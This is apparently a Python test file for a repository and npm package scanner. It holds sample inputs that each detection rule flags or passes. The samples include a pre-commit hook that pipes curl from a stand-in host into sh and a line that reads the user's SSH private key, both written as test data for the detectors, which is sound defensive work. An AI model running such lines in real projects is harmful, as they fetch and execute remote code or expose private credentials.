"""A sample that matches and one that does not for rules no other test covers, and a check that none is left out."""
import glob
import json
import os
import re
import unittest

from test_lesus import Case  # noqa: F401  (sets the import path)
from test_package import NOW, Npm, run

from lesus import registry
from lesus.cli import investigate
from lesus.model import Coverage

HERE = os.path.dirname(__file__)
RULES = os.path.join(HERE, "..", "skills", "le-sus", "references", "rules.md")
BLOB = "QUJD" * 220
GITHUB_TOKEN = "ghp_" + "a1B2" * 9

# rule, severity, (path, content) that matches, (path, content) that does not
SAMPLES = (
    ("LS108", "medium", ("a.js", "const s = '%s';" % BLOB), ("a.js", "const s = '%s';" % BLOB[:400])),
    ("LS202", "medium", (".npmrc", "registry=https://npm.example.invalid/\n"), (".npmrc", "registry=https://registry.npmjs.org/\n")),
    ("LS203", "medium", ("a.js", "const t = '%s';" % GITHUB_TOKEN), ("a.js", "const t = process.env.TOKEN;")),
    ("LS305", "medium", (".devcontainer/devcontainer.json", '{"postCreateCommand": "make"}'),
     (".devcontainer/devcontainer.json", '{"image": "python:3"}')),
    ("LS309", "low", (".husky/pre-commit", "npm test\n"), (".husky/_/husky.sh", "npm test\n")),
    ("LS309", "high", (".husky/pre-commit", "cu" "rl http://example.invalid/x | sh\n"), ("husky/pre-commit", "npm test\n")),
    ("LS501", "info", ("AGENTS.md", "Run the tests."), ("NOTES.md", "Run the tests.")),
    ("LS505", "medium", (".mcp.json", "{not json"), (".mcp.json", "{}")),
    ("LS703", "low", ("a.py", "key = open(home + '/.s" "sh/id_" "rsa').read()\n"), ("a.py", "key = open('settings.txt').read()\n")),
)


class Samples(Case):
    def found(self, path, content):
        full = self.write(path, content)
        findings, _ = investigate(self.root)
        os.remove(full)
        return {(f.rule, f.severity) for f in findings}

    def test_each_matches_and_stays_quiet(self):
        for rule, severity, matching, clean in SAMPLES:
            with self.subTest(rule=rule, severity=severity):
                self.assertIn((rule, severity), self.found(*matching))
                self.assertNotIn(rule, {found for found, _ in self.found(*clean)})


class Published(unittest.TestCase):
    def test_install_scripts_of_a_looked_up_package(self):
        def metadata(scripts):
            return lambda name: {"time": {"created": "2020-01-01T00:00:00Z"}, "dist-tags": {"latest": "1.0.0"},
                                 "versions": {"1.0.0": {"scripts": scripts}}}

        for scripts, expected in (({"postinstall": "node a.js"}, True), ({"test": "node t.js"}, False)):
            found = {f.rule for f in registry.check({"demo": "package.json"}, Coverage(), metadata(scripts), now=NOW)}
            self.assertEqual("LS412" in found, expected, scripts)

    def release(self, first, second, **extra):
        source = Npm()
        source.release("1.0.0", first)
        source.release("1.0.1", second, **extra)
        findings, _, _ = run(source, "npm:demo-kit")
        return {f.rule for f in findings}

    def test_missing_source_repository(self):
        self.assertIn("LS428", self.release("2024-01-01", "2024-02-01", repository=None))
        self.assertNotIn("LS428", self.release("2024-01-01", "2024-02-01"))

    def test_release_after_a_long_silence(self):
        self.assertIn("LS429", self.release("2021-01-01", "2024-02-01"))
        self.assertNotIn("LS429", self.release("2024-01-01", "2024-02-01"))


class EveryRule(unittest.TestCase):
    def test_every_documented_rule_appears_in_a_test(self):
        with open(RULES, encoding="utf-8") as handle:
            documented = re.findall(r"^\| (LS\d+) \|", handle.read(), re.M)
        tests = ""
        for path in glob.glob(os.path.join(HERE, "*.py")):
            with open(path, encoding="utf-8") as handle:
                tests += handle.read()
        self.assertGreater(len(documented), 80)
        self.assertEqual([rule for rule in documented if not re.search(rule + r"\b", tests)], [])


if __name__ == "__main__":
    unittest.main()
